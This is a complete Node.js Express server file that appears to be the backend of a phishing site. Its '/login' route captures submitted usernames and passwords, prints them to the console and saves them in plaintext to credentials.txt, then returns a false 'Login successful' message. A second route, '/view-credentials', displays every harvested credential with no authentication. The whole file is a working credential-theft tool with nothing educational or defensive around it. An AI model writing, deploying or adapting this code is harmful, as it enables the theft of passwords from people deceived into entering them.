const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000; // Use Render's PORT

// Middleware to parse JSON
app.use(express.json());
app.use(express.static('.')); // Serve your HTML and CSS files

// Route to capture login credentials
app.post('/login', (req, res) => {
  const { username, password } = req.body;

  // Log credentials to console
  console.log(`Captured credentials: Username: ${username}, Password: ${password}`);

  // Save credentials to a file
  const logData = `${new Date().toISOString()} - Username: ${username}, Password: ${password}\n`;
  fs.appendFile(path.join(__dirname, 'credentials.txt'), logData, (err) => {
    if (err) {
      console.error('Error saving credentials:', err);
    }
  });

  // Send response back to client
  res.json({ success: true, message: 'Login successful' });
});

// Add this route to view captured credentials
app.get('/view-credentials', (req, res) => {
  fs.readFile(path.join(__dirname, 'credentials.txt'), 'utf8', (err, data) => {
    if (err) {
      return res.status(500).send('Error reading credentials file');
    }
    res.send(`<pre>${data}</pre>`);
  });
});

// Start the server
app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});